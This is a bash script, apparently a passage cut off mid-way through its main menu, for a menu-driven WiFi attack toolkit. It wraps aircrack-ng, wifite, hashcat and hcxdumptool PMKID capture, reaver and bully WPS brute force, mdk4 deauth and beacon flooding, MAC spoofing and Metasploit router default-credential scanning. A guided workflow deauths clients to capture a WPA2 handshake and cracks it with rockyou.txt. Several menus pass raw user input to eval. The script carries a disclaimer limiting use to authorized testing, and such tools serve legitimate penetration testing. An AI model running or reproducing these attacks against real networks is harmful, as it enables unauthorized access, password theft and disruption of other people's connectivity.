#!/usr/bin/env bash

# ═══════════════════════════════════════════════════════════════
#   Anon's WiFi Toolkit
#   c0d3d By @non G00nz
#   For use ONLY on networks you own or have explicit permission
#   to test. Unauthorized use is illegal.
# ═══════════════════════════════════════════════════════════════

set -uo pipefail

# ── Colors ────────────────────────────────────────────────────
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
BOLD='\033[1m'
RESET='\033[0m'

# ── Globals ───────────────────────────────────────────────────
IFACE=""
MONITOR_IFACE=""
LOG_DIR="$HOME/wifi_pentest_logs"
CAPTURE_DIR="$HOME/wifi_pentest_captures"
WORDLIST="/usr/share/wordlists/rockyou.txt"

# ═══════════════════════════════════════════════════════════════
# SECTION 1 — ROOT & DEPENDENCY CHECK
# ═══════════════════════════════════════════════════════════════

check_root() {
    if [ "$EUID" -ne 0 ]; then
        echo -e "${RED}[!] This script must be run as root.${RESET}"
        echo -e "${YELLOW}    Run: sudo bash $0${RESET}"
        exit 1
    fi
}

detect_pkg_manager() {
    if command -v apt &> /dev/null; then
        PKG_UPDATE="apt update -y"
        INSTALL_CMD="apt install -y"
    elif command -v dnf &> /dev/null; then
        PKG_UPDATE="dnf check-update"
        INSTALL_CMD="dnf install -y"
    elif command -v pacman &> /dev/null; then
        PKG_UPDATE="pacman -Sy"
        INSTALL_CMD="pacman -S --noconfirm"
    else
        echo -e "${RED}[!] Unsupported package manager. Install tools manually.${RESET}"
        exit 1
    fi
}

ensure_installed() {
    local binary="$1"
    local package="${2:-$1}"

    if ! command -v "$binary" &> /dev/null; then
        echo -e "${YELLOW}[~] '$binary' not found. Installing '$package'...${RESET}"
        $INSTALL_CMD "$package" 2>/dev/null
        if ! command -v "$binary" &> /dev/null; then
            echo -e "${RED}[!] Failed to install '$binary'. Skipping.${RESET}"
        else
            echo -e "${GREEN}[+] '$binary' installed successfully.${RESET}"
        fi
    else
        echo -e "${GREEN}[+] '$binary' is already installed.${RESET}"
    fi
}

install_all_tools() {
    echo -e "\n${CYAN}${BOLD}[*] Updating package lists...${RESET}"
    $PKG_UPDATE &> /dev/null

    echo -e "${CYAN}[*] Checking and installing all required tools...${RESET}\n"

    # Core aircrack-ng suite
    ensure_installed airmon-ng aircrack-ng
    ensure_installed airodump-ng aircrack-ng
    ensure_installed aireplay-ng aircrack-ng
    ensure_installed aircrack-ng aircrack-ng
    ensure_installed airdecap-ng aircrack-ng
    ensure_installed airtun-ng aircrack-ng
    ensure_installed packetforge-ng aircrack-ng
    ensure_installed airbase-ng aircrack-ng

    # Wifite
    ensure_installed wifite wifite

    # Fern WiFi Cracker (GUI)
    ensure_installed fern-wifi-cracker fern-wifi-cracker 2>/dev/null || \
        install_fern_manual

    # Hashcat (GPU-accelerated cracking)
    ensure_installed hashcat hashcat

    # Hcxtools (PMKID attacks)
    ensure_installed hcxdumptool hcxdumptool
    ensure_installed hcxpcapngtool hcxtools

    # Reaver (WPS attacks)
    ensure_installed reaver reaver

    # Bully (WPS bruteforce)
    ensure_installed bully bully

    # Cowpatty (WPA pre-computed attacks)
    ensure_installed cowpatty cowpatty

    # MDK4 (deauth/beacon flooding)
    ensure_installed mdk4 mdk4

    # Wireshark / tshark (packet analysis)
    ensure_installed tshark tshark
    ensure_installed wireshark wireshark

    # Metasploit Framework
    ensure_installed msfconsole metasploit-framework 2>/dev/null || \
        install_metasploit_manual

    # Nmap (network scanning)
    ensure_installed nmap nmap

    # Netdiscover (ARP discovery)
    ensure_installed netdiscover netdiscover

    # Macchanger (MAC spoofing)
    ensure_installed macchanger macchanger

    # John the Ripper (password cracking)
    ensure_installed john john

    # Pyrit (WPA GPU cracking - Python)
    ensure_installed pyrit pyrit 2>/dev/null || \
        echo -e "${YELLOW}[~] Pyrit not available in repo — skipping.${RESET}"

    # Wordlist - rockyou.txt
    install_wordlist

    # Create log/capture directories
    mkdir -p "$LOG_DIR" "$CAPTURE_DIR"

    echo -e "\n${GREEN}${BOLD}[+] All tools checked/installed.${RESET}\n"
}

# ── Manual Fern Install ───────────────────────────────────────
install_fern_manual() {
    echo -e "${YELLOW}[~] Attempting manual Fern WiFi Cracker install...${RESET}"
    $INSTALL_CMD python3 python3-pip python3-pyqt5 &> /dev/null
    if [ ! -d "/opt/fern-wifi-cracker" ]; then
        git clone https://github.com/savio-code/fern-wifi-cracker.git \
            /opt/fern-wifi-cracker &> /dev/null && \
        echo -e "${GREEN}[+] Fern cloned to /opt/fern-wifi-cracker${RESET}" || \
        echo -e "${RED}[!] Fern manual install failed.${RESET}"
    else
        echo -e "${GREEN}[+] Fern already present at /opt/fern-wifi-cracker${RESET}"
    fi
}

# ── Manual Metasploit Install ─────────────────────────────────
install_metasploit_manual() {
    echo -e "${YELLOW}[~] Attempting Metasploit install via official installer...${RESET}"
    if command -v curl &> /dev/null; then
        curl -fsSL https://apt.metasploit.com/metasploit-omnibus/public/repo/repos/apt/pool/main/p/metasploit-framework/metasploit-framework_latest_amd64.deb \
            -o /tmp/metasploit.deb &> /dev/null && \
        dpkg -i /tmp/metasploit.deb &> /dev/null && \
        echo -e "${GREEN}[+] Metasploit installed.${RESET}" || \
        echo -e "${YELLOW}[~] Try: curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall && chmod +x msfinstall && ./msfinstall${RESET}"
    fi
}

# ── Wordlist Installer ────────────────────────────────────────
install_wordlist() {
    if [ ! -f "$WORDLIST" ]; then
        echo -e "${YELLOW}[~] rockyou.txt not found. Installing wordlists...${RESET}"
        $INSTALL_CMD wordlists &> /dev/null
        if [ -f "/usr/share/wordlists/rockyou.txt.gz" ]; then
            gunzip /usr/share/wordlists/rockyou.txt.gz
            echo -e "${GREEN}[+] rockyou.txt extracted.${RESET}"
        elif [ ! -f "$WORDLIST" ]; then
            echo -e "${YELLOW}[~] Downloading rockyou.txt manually...${RESET}"
            curl -L "https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt" \
                -o "$WORDLIST" 2>/dev/null && \
            echo -e "${GREEN}[+] rockyou.txt downloaded.${RESET}" || \
            echo -e "${RED}[!] Could not get rockyou.txt. Set WORDLIST path manually.${RESET}"
        fi
    else
        echo -e "${GREEN}[+] rockyou.txt already present.${RESET}"
    fi
}

# ═══════════════════════════════════════════════════════════════
# SECTION 2 — INTERFACE SELECTION & MONITOR MODE
# ═══════════════════════════════════════════════════════════════

select_interface() {
    echo -e "\n${CYAN}${BOLD}[*] Available wireless interfaces:${RESET}"
    iw dev 2>/dev/null | grep Interface | awk '{print NR". "$2}' || \
        ip link show | grep -E "^[0-9]" | awk '{print $2}' | tr -d ':'
    echo ""
    read -rp "$(echo -e ${YELLOW}"Enter interface name (e.g. wlan0): "${RESET})" IFACE
    if [ -z "$IFACE" ]; then
        echo -e "${RED}[!] No interface entered.${RESET}"
        return 1
    fi
    echo -e "${GREEN}[+] Interface set to: $IFACE${RESET}"
}

enable_monitor_mode() {
    if [ -z "$IFACE" ]; then select_interface; fi
    echo -e "\n${CYAN}[*] Enabling monitor mode on $IFACE...${RESET}"

    # Kill interfering processes first
    airmon-ng check kill
    sleep 1

    airmon-ng start "$IFACE"
    sleep 2

    # Detect new monitor interface name (may become wlan0mon, etc.)
    MONITOR_IFACE=$(iw dev 2>/dev/null | grep Interface | grep -v "$IFACE$" | \
        tail -1 | awk '{print $2}')
    if [ -z "$MONITOR_IFACE" ]; then
        MONITOR_IFACE="${IFACE}mon"
    fi

    echo -e "${GREEN}[+] Monitor interface: $MONITOR_IFACE${RESET}"
}

disable_monitor_mode() {
    local mon="${MONITOR_IFACE:-${IFACE}mon}"
    echo -e "\n${CYAN}[*] Disabling monitor mode on $mon...${RESET}"
    airmon-ng stop "$mon" 2>/dev/null
    service NetworkManager restart 2>/dev/null || \
        systemctl restart NetworkManager 2>/dev/null
    echo -e "${GREEN}[+] Monitor mode disabled. NetworkManager restarted.${RESET}"
}

spoof_mac() {
    if [ -z "$IFACE" ]; then select_interface; fi
    echo -e "\n${CYAN}[*] Spoofing MAC address on $IFACE...${RESET}"
    ip link set "$IFACE" down
    macchanger -r "$IFACE"
    ip link set "$IFACE" up
    echo -e "${GREEN}[+] MAC spoofed.${RESET}"
}

# ═══════════════════════════════════════════════════════════════
# SECTION 3 — TOOL LAUNCHERS
# ═══════════════════════════════════════════════════════════════

# ── Wifite ─────────────────────────────────────────────────────
run_wifite() {
    echo -e "\n${CYAN}${BOLD}[*] Launching Wifite (automated WPA/WEP attacker)...${RESET}"
    echo -e "${YELLOW}Options:${RESET}"
    echo "  1) Auto attack all networks (wifite)"
    echo "  2) Target specific BSSID (wifite --bssid XX:XX:XX:XX:XX:XX)"
    echo "  3) WPS attacks only (wifite --wps)"
    echo "  4) WPA handshake capture only (wifite --wpa --no-wps)"
    echo "  5) Use custom wordlist"
    echo "  6) Custom wifite command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-6]: "${RESET})" choice

    case $choice in
        1) wifite ;;
        2)
            read -rp "Enter BSSID: " bssid
            wifite --bssid "$bssid" ;;
        3) wifite --wps ;;
        4) wifite --wpa --no-wps ;;
        5)
            read -rp "Enter wordlist path: " wl
            wifite --dict "${wl:-$WORDLIST}" ;;
        6)
            read -rp "Enter full wifite command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Airmon-ng ──────────────────────────────────────────────────
run_airmon() {
    echo -e "\n${CYAN}${BOLD}[*] Airmon-ng Menu${RESET}"
    echo "  1) Start monitor mode"
    echo "  2) Stop monitor mode"
    echo "  3) Check interfering processes"
    echo "  4) Kill interfering processes"
    echo "  5) Show all interfaces (airmon-ng)"
    read -rp "$(echo -e ${YELLOW}"Choose [1-5]: "${RESET})" choice

    case $choice in
        1) enable_monitor_mode ;;
        2) disable_monitor_mode ;;
        3) airmon-ng check ;;
        4) airmon-ng check kill ;;
        5) airmon-ng ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Airodump-ng ────────────────────────────────────────────────
run_airodump() {
    if [ -z "$MONITOR_IFACE" ]; then enable_monitor_mode; fi
    echo -e "\n${CYAN}${BOLD}[*] Airodump-ng Menu${RESET}"
    echo "  1) Scan all networks"
    echo "  2) Target specific network (capture handshake)"
    echo "  3) Filter by channel"
    echo "  4) Custom airodump-ng command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-4]: "${RESET})" choice

    CAPFILE="$CAPTURE_DIR/capture_$(date +%Y%m%d_%H%M%S)"

    case $choice in
        1)
            echo -e "${YELLOW}[*] Scanning... Press Ctrl+C to stop.${RESET}"
            airodump-ng "$MONITOR_IFACE" ;;
        2)
            read -rp "Enter target BSSID: " bssid
            read -rp "Enter channel: " chan
            echo -e "${YELLOW}[*] Capturing to $CAPFILE — press Ctrl+C to stop.${RESET}"
            airodump-ng --bssid "$bssid" -c "$chan" \
                -w "$CAPFILE" "$MONITOR_IFACE" ;;
        3)
            read -rp "Enter channel number: " chan
            airodump-ng -c "$chan" -w "$CAPFILE" "$MONITOR_IFACE" ;;
        4)
            read -rp "Enter full airodump-ng command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Aireplay-ng ────────────────────────────────────────────────
run_aireplay() {
    if [ -z "$MONITOR_IFACE" ]; then enable_monitor_mode; fi
    echo -e "\n${CYAN}${BOLD}[*] Aireplay-ng Menu${RESET}"
    echo "  1) Deauthentication attack (force handshake capture)"
    echo "  2) Fake authentication"
    echo "  3) ARP request replay (WEP)"
    echo "  4) Chopchop attack (WEP)"
    echo "  5) Fragmentation attack (WEP)"
    echo "  6) Custom aireplay-ng command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-6]: "${RESET})" choice

    case $choice in
        1)
            read -rp "Enter target BSSID: " bssid
            read -rp "Enter client MAC (or 'FF:FF:FF:FF:FF:FF' for broadcast): " client
            read -rp "Number of deauth packets (0=infinite): " count
            aireplay-ng --deauth "${count:-10}" -a "$bssid" \
                -c "$client" "$MONITOR_IFACE" ;;
        2)
            read -rp "Enter AP BSSID: " bssid
            aireplay-ng --fakeauth 0 -a "$bssid" "$MONITOR_IFACE" ;;
        3)
            read -rp "Enter AP BSSID: " bssid
            aireplay-ng --arpreplay -b "$bssid" "$MONITOR_IFACE" ;;
        4)
            read -rp "Enter AP BSSID: " bssid
            aireplay-ng --chopchop -b "$bssid" "$MONITOR_IFACE" ;;
        5)
            read -rp "Enter AP BSSID: " bssid
            aireplay-ng --fragment -b "$bssid" "$MONITOR_IFACE" ;;
        6)
            read -rp "Enter full aireplay-ng command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Aircrack-ng ────────────────────────────────────────────────
run_aircrack() {
    echo -e "\n${CYAN}${BOLD}[*] Aircrack-ng Menu${RESET}"
    echo "  1) Crack WPA/WPA2 handshake with rockyou.txt"
    echo "  2) Crack WPA/WPA2 with custom wordlist"
    echo "  3) Crack WEP .cap file"
    echo "  4) List capture files"
    echo "  5) Custom aircrack-ng command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-5]: "${RESET})" choice

    case $choice in
        1)
            read -rp "Enter path to .cap file: " capfile
            read -rp "Enter target BSSID (or leave blank): " bssid
            if [ -n "$bssid" ]; then
                aircrack-ng -b "$bssid" -w "$WORDLIST" "$capfile"
            else
                aircrack-ng -w "$WORDLIST" "$capfile"
            fi ;;
        2)
            read -rp "Enter path to .cap file: " capfile
            read -rp "Enter wordlist path: " wordlist
            read -rp "Enter target BSSID (or leave blank): " bssid
            if [ -n "$bssid" ]; then
                aircrack-ng -b "$bssid" -w "$wordlist" "$capfile"
            else
                aircrack-ng -w "$wordlist" "$capfile"
            fi ;;
        3)
            read -rp "Enter path to .cap file: " capfile
            aircrack-ng "$capfile" ;;
        4)
            echo -e "${CYAN}Capture files in $CAPTURE_DIR:${RESET}"
            ls -lh "$CAPTURE_DIR"/*.cap 2>/dev/null || \
                echo "No .cap files found." ;;
        5)
            read -rp "Enter full aircrack-ng command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Hashcat ────────────────────────────────────────────────────
run_hashcat() {
    echo -e "\n${CYAN}${BOLD}[*] Hashcat Menu (GPU-accelerated cracking)${RESET}"
    echo "  1) Crack WPA2 PMKID hash (mode 22000)"
    echo "  2) Crack WPA2 handshake HCCAPX (mode 2500)"
    echo "  3) Dictionary attack on hash file"
    echo "  4) Brute-force attack"
    echo "  5) Benchmark GPU"
    echo "  6) Custom hashcat command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-6]: "${RESET})" choice

    case $choice in
        1)
            read -rp "Enter .pmkid or .hc22000 file path: " hfile
            hashcat -m 22000 "$hfile" "$WORDLIST" ;;
        2)
            read -rp "Enter .hccapx file path: " hfile
            hashcat -m 2500 "$hfile" "$WORDLIST" ;;
        3)
            read -rp "Enter hash file: " hfile
            read -rp "Enter hash mode (e.g. 22000): " mode
            read -rp "Enter wordlist: " wl
            hashcat -m "$mode" "$hfile" "${wl:-$WORDLIST}" ;;
        4)
            read -rp "Enter hash file: " hfile
            read -rp "Enter hash mode: " mode
            read -rp "Enter mask (e.g. ?a?a?a?a?a?a?a?a for 8-char): " mask
            hashcat -m "$mode" -a 3 "$hfile" "$mask" ;;
        5) hashcat -b ;;
        6)
            read -rp "Enter full hashcat command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── HCXDUMPTOOL / HCXTOOLS (PMKID) ────────────────────────────
run_hcxtools() {
    if [ -z "$MONITOR_IFACE" ]; then enable_monitor_mode; fi
    echo -e "\n${CYAN}${BOLD}[*] PMKID Attack via hcxdumptool${RESET}"
    echo "  1) Capture PMKID (passive, all networks)"
    echo "  2) Capture PMKID (target specific BSSID)"
    echo "  3) Convert .pcapng to hashcat format (hcxpcapngtool)"
    read -rp "$(echo -e ${YELLOW}"Choose [1-3]: "${RESET})" choice

    PMKID_FILE="$CAPTURE_DIR/pmkid_$(date +%Y%m%d_%H%M%S).pcapng"

    case $choice in
        1)
            echo -e "${YELLOW}[*] Capturing to $PMKID_FILE — press Ctrl+C to stop.${RESET}"
            hcxdumptool -i "$MONITOR_IFACE" -o "$PMKID_FILE" \
                --active_beacon --enable_status=3 ;;
        2)
            read -rp "Enter target BSSID (no colons, e.g. AABBCCDDEEFF): " bssid
            echo "$bssid" > /tmp/target_bssid.txt
            hcxdumptool -i "$MONITOR_IFACE" -o "$PMKID_FILE" \
                --filterlist_ap=/tmp/target_bssid.txt \
                --filtermode=2 --enable_status=3 ;;
        3)
            read -rp "Enter .pcapng file: " pcap
            OUTFILE="${pcap%.pcapng}.hc22000"
            hcxpcapngtool -o "$OUTFILE" "$pcap"
            echo -e "${GREEN}[+] Hash file saved to $OUTFILE${RESET}"
            echo -e "${CYAN}[*] Now run Hashcat -> option 1 with this file.${RESET}" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Reaver (WPS) ───────────────────────────────────────────────
run_reaver() {
    if [ -z "$MONITOR_IFACE" ]; then enable_monitor_mode; fi
    echo -e "\n${CYAN}${BOLD}[*] Reaver — WPS PIN Bruteforce${RESET}"
    echo "  1) Standard WPS attack"
    echo "  2) Pixie Dust attack"
    echo "  3) Custom reaver command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-3]: "${RESET})" choice

    read -rp "Enter target BSSID: " bssid

    case $choice in
        1) reaver -i "$MONITOR_IFACE" -b "$bssid" -vv ;;
        2) reaver -i "$MONITOR_IFACE" -b "$bssid" -K 1 -vv ;;
        3)
            read -rp "Enter full reaver command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Bully (WPS) ────────────────────────────────────────────────
run_bully() {
    if [ -z "$MONITOR_IFACE" ]; then enable_monitor_mode; fi
    echo -e "\n${CYAN}${BOLD}[*] Bully — WPS Bruteforce${RESET}"
    read -rp "Enter target BSSID: " bssid
    read -rp "Enter channel: " chan
    echo "  1) Standard WPS bruteforce"
    echo "  2) Pixie Dust attack"
    read -rp "$(echo -e ${YELLOW}"Choose [1-2]: "${RESET})" choice

    case $choice in
        1) bully -b "$bssid" -c "$chan" "$MONITOR_IFACE" ;;
        2) bully -b "$bssid" -c "$chan" -d "$MONITOR_IFACE" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Fern WiFi Cracker (GUI) ────────────────────────────────────
run_fern() {
    echo -e "\n${CYAN}${BOLD}[*] Launching Fern WiFi Cracker (GUI)...${RESET}"
    if command -v fern-wifi-cracker &> /dev/null; then
        fern-wifi-cracker &
    elif [ -f "/opt/fern-wifi-cracker/execute.py" ]; then
        cd /opt/fern-wifi-cracker && python3 execute.py &
    else
        echo -e "${RED}[!] Fern not found. Run 'Install/Update All Tools' first.${RESET}"
    fi
}

# ── MDK4 (Deauth / Beacon Flood) ──────────────────────────────
run_mdk4() {
    if [ -z "$MONITOR_IFACE" ]; then enable_monitor_mode; fi
    echo -e "\n${CYAN}${BOLD}[*] MDK4 Menu${RESET}"
    echo "  1) Deauthentication / Disassociation flood"
    echo "  2) Beacon flood (fake APs)"
    echo "  3) Authentication DoS"
    echo "  4) Custom mdk4 command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-4]: "${RESET})" choice

    case $choice in
        1)
            read -rp "Enter target BSSID: " bssid
            mdk4 "$MONITOR_IFACE" d -B "$bssid" ;;
        2)
            mdk4 "$MONITOR_IFACE" b ;;
        3)
            read -rp "Enter target BSSID: " bssid
            mdk4 "$MONITOR_IFACE" a -a "$bssid" ;;
        4)
            read -rp "Enter full mdk4 command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Cowpatty ───────────────────────────────────────────────────
run_cowpatty() {
    echo -e "\n${CYAN}${BOLD}[*] Cowpatty — WPA PSK Dictionary Cracker${RESET}"
    read -rp "Enter .cap file path: " capfile
    read -rp "Enter SSID of the network: " ssid
    read -rp "Enter wordlist path (blank for rockyou): " wordlist
    cowpatty -r "$capfile" -f "${wordlist:-$WORDLIST}" -s "$ssid"
}

# ── Metasploit ─────────────────────────────────────────────────
run_metasploit() {
    echo -e "\n${CYAN}${BOLD}[*] Metasploit Framework Menu${RESET}"
    echo "  1) Launch msfconsole (interactive)"
    echo "  2) WiFi Evil Twin AP module"
    echo "  3) WPS scan via auxiliary module"
    echo "  4) Router/AP default credential scanner"
    echo "  5) Custom msfconsole command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-5]: "${RESET})" choice

    case $choice in
        1) msfconsole ;;
        2)
            msfconsole -x "use auxiliary/scanner/wifi/iwlist; run" ;;
        3)
            msfconsole -x "use auxiliary/scanner/wireless/wps_enum; run" ;;
        4)
            read -rp "Enter router IP: " rip
            msfconsole -x \
                "use auxiliary/scanner/http/router_default_creds; \
                set RHOSTS $rip; run" ;;
        5)
            read -rp "Enter msfconsole command: " cmd
            msfconsole -x "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Nmap (Network Discovery) ───────────────────────────────────
run_nmap() {
    echo -e "\n${CYAN}${BOLD}[*] Nmap — Network Scanner${RESET}"
    echo "  1) Quick scan subnet (e.g. 192.168.1.0/24)"
    echo "  2) Full port scan on target"
    echo "  3) OS + service detection"
    echo "  4) Vulnerability scan (--script vuln)"
    echo "  5) Custom nmap command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-5]: "${RESET})" choice

    case $choice in
        1)
            read -rp "Enter subnet (e.g. 192.168.1.0/24): " subnet
            nmap -sn "$subnet" ;;
        2)
            read -rp "Enter target IP: " ip
            nmap -p- "$ip" ;;
        3)
            read -rp "Enter target IP: " ip
            nmap -A "$ip" ;;
        4)
            read -rp "Enter target IP: " ip
            nmap --script vuln "$ip" ;;
        5)
            read -rp "Enter full nmap command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── Netdiscover ────────────────────────────────────────────────
run_netdiscover() {
    echo -e "\n${CYAN}${BOLD}[*] Netdiscover — ARP Network Discovery${RESET}"
    read -rp "Enter subnet range (e.g. 192.168.1.0/24): " subnet
    if [ -n "$subnet" ]; then
        netdiscover -r "$subnet"
    else
        netdiscover
    fi
}

# ── Wireshark / Tshark ─────────────────────────────────────────
run_wireshark() {
    echo -e "\n${CYAN}${BOLD}[*] Packet Analysis Menu${RESET}"
    echo "  1) Launch Wireshark GUI"
    echo "  2) Capture with tshark (terminal)"
    echo "  3) Analyze existing .cap file with tshark"
    read -rp "$(echo -e ${YELLOW}"Choose [1-3]: "${RESET})" choice

    case $choice in
        1)
            wireshark & ;;
        2)
            if [ -z "$IFACE" ]; then select_interface; fi
            TSHARK_OUT="$CAPTURE_DIR/tshark_$(date +%Y%m%d_%H%M%S).pcap"
            echo -e "${YELLOW}[*] Capturing to $TSHARK_OUT — Ctrl+C to stop.${RESET}"
            tshark -i "$IFACE" -w "$TSHARK_OUT" ;;
        3)
            read -rp "Enter .cap/.pcap file path: " capfile
            tshark -r "$capfile" | less ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ── John the Ripper ────────────────────────────────────────────
run_john() {
    echo -e "\n${CYAN}${BOLD}[*] John the Ripper${RESET}"
    echo "  1) Crack WPA handshake (hccap format)"
    echo "  2) Crack hash file with rockyou.txt"
    echo "  3) Custom john command"
    read -rp "$(echo -e ${YELLOW}"Choose [1-3]: "${RESET})" choice

    case $choice in
        1)
            read -rp "Enter .hccap file: " hfile
            john --wordlist="$WORDLIST" --format=wpapsk "$hfile" ;;
        2)
            read -rp "Enter hash file: " hfile
            john --wordlist="$WORDLIST" "$hfile" ;;
        3)
            read -rp "Enter full john command: " cmd
            eval "$cmd" ;;
        *) echo -e "${RED}Invalid option.${RESET}" ;;
    esac
}

# ═══════════════════════════════════════════════════════════════
# SECTION 4 — FULL ATTACK WORKFLOW (Guided)
# ═══════════════════════════════════════════════════════════════

run_full_workflow() {
    echo -e "\n${MAGENTA}${BOLD}[*] Guided WPA2 Handshake Capture + Crack Workflow${RESET}"
    echo -e "${YELLOW}Step 1: Select interface and enable monitor mode${RESET}"
    select_interface
    enable_monitor_mode

    echo -e "\n${YELLOW}Step 2: Scan for networks (close airodump when you see your target)${RESET}"
    sleep 2
    airodump-ng "$MONITOR_IFACE"

    read -rp "Enter target BSSID: " TARGET_BSSID
    read -rp "Enter target channel: " TARGET_CHAN
    read -rp "Enter target SSID: " TARGET_SSID

    CAPFILE="$CAPTURE_DIR/${TARGET_SSID}_$(date +%Y%m%d_%H%M%S)"

    echo -e "\n${YELLOW}Step 3: Capturing handshake for $TARGET_SSID...${RESET}"
    airodump-ng --bssid "$TARGET_BSSID" -c "$TARGET_CHAN" \
        -w "$CAPFILE" "$MONITOR_IFACE" &
    DUMP_PID=$!

    sleep 5
    echo -e "\n${YELLOW}Step 4: Sending deauth to force handshake...${RESET}"
    aireplay-ng --deauth 10 -a "$TARGET_BSSID" "$MONITOR_IFACE"

    sleep 10
    kill $DUMP_PID 2>/dev/null

    echo -e "\n${YELLOW}Step 5: Cracking with aircrack-ng...${RESET}"
    aircrack-ng -b "$TARGET_BSSID" -w "$WORDLIST" "${CAPFILE}-01.cap"

    echo -e "\n${YELLOW}Step 6: Disabling monitor mode...${RESET}"
    disable_monitor_mode

    echo -e "${GREEN}${BOLD}[+] Workflow complete!${RESET}"
}

# ═══════════════════════════════════════════════════════════════
# SECTION 5 — MAIN MENU
# ═══════════════════════════════════════════════════════════════

print_banner() {
    clear
    echo -e "${RED}${BOLD}"
    echo "   █████╗ ███╗   ██╗ ██████╗ ███╗   ██╗███████╗"
    echo " ██╔══██╗████╗  ██║██╔═══██╗████╗  ██║██╔════╝"
    echo " ███████║██╔██╗ ██║██║   ██║██╔██╗ ██║███████╗"
    echo " ██╔══██║██║╚██╗██║██║   ██║██║╚██╗██║╚════██║"
    echo " ██║  ██║██║ ╚████║╚██████╔╝██║ ╚████║███████║"
    echo " ╚═╝  ╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚═╝  ╚═══╝╚══════╝"
    echo ""
    echo " ██╗    ██╗██╗███████╗██╗    ████████╗ ██████╗  ██████╗ ██╗      ██╗  ██╗██╗████████╗"
    echo " ██║    ██║██║██╔════╝██║    ╚══██╔══╝██╔═══██╗██╔═══██╗██║      ██║ ██╔╝██║╚══██╔══╝"
    echo " ██║ █╗ ██║██║█████╗  ██║       ██║   ██║   ██║██║   ██║██║      █████╔╝ ██║   ██║   "
    echo " ██║███╗██║██║██╔══╝  ██║       ██║   ██║   ██║██║   ██║██║      ██╔═██╗ ██║   ██║   "
    echo " ╚███╔███╔╝██║██║     ██║       ██║   ╚██████╔╝╚██████╔╝███████╗ ██║  ██╗██║   ██║   "
    echo "  ╚══╝╚══╝ ╚═╝╚═╝     ╚═╝       ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝ ╚═╝  ╚═╝╚═╝   ╚═╝   "
    echo -e "${RESET}"
    echo -e "${MAGENTA}${BOLD}         c0d3d By @non G00nz${RESET}"
    echo -e "${YELLOW}         For use ONLY on networks you own or have${RESET}"
    echo -e "${YELLOW}         explicit written permission to test.${RESET}"
    echo -e "${BLUE}  Interface: ${GREEN}${IFACE:-not set}   ${BLUE}Monitor: ${GREEN}${MONITOR_IFACE:-not set}${RESET}"
    echo -e "${BLUE}  Captures : ${GREEN}$CAPTURE_DIR${RESET}"
    echo ""
}

main_menu() {
    while true; do
        print_banner
        echo -e "${BOLD}  ── Interface & Setup ──────────────────────────────${RESET}"
        echo "   [0]  Install / Update ALL tools"
        echo "   [1]  Select wireless interface"
        echo "   [2]  Enable monitor mode (airmon-ng)"
        echo "   [3]  Disable monitor mode"
        echo "   [4]  Spoof MAC address (macchanger)"
        echo ""
        echo -e "${BOLD}  ── Automated Attacks ──────────────────────────────${RESET}"
        echo "   [5]  Wifite (automated WPA/WEP/WPS attacker)"
        echo "   [6]  Guided WPA2 full workflow (capture + crack)"
        echo ""
        echo -e "${BOLD}  ── Manual Attack Tools ────────────────────────────${RESET}"
        echo "   [7]  Airodump-ng (scan / capture handshakes)"
        echo "   [8]  Aireplay-ng (deauth / injection attacks)"
        echo "   [9]  Aircrack-ng (crack WPA/WEP captures)"
        echo "   [10] Hashcat (GPU crack WPA2/PMKID)"
        echo "   [11] hcxdumptool + hcxtools (PMKID attack)"
        echo "   [12] Reaver (WPS PIN bruteforce)"
        echo "   [13] Bully (WPS PIN bruteforce)"
        echo "   [14] Cowpatty (WPA dictionary cracker)"
        echo "   [15] MDK4 (deauth / beacon flooding)"
        echo "   [16] Fern WiFi Cracker (GUI)"
        echo ""
        echo -e "${BOLD}  ── Post-Exploitation & Recon ──────────────────────${RESET}"
        echo "   [17] Metasploit Framework"
        echo "   [18] Nmap (network scanner)"
        echo "   [19] Netdiscover (ARP discovery)"
        echo "   [20] Wireshark / tshark (packet analysis)"
        echo "   [21] John the Ripper (password cracker)"
        echo "   [22] Airmon-ng (interface management)"
        echo ""
        echo "   [Q]  Quit"
        echo ""
        read -rp "$(echo -e ${YELLOW}"  Select an option: "${RESET})" opt

        case $opt in
            0)  install_all_tools ;;
            1)  select_interface ;;
            2)  enable_monitor_mode ;;
            3)  disable_monitor_mode ;;
            4)  spoof_mac ;;
            5)  run_wifite ;;
            6)  run_full_workflow ;;
            7)  run_airodump ;;
            8)  run_aireplay ;;
            9)  run_aircrack ;;
            10) run_hashcat ;;
            11) run_hcxtools ;;
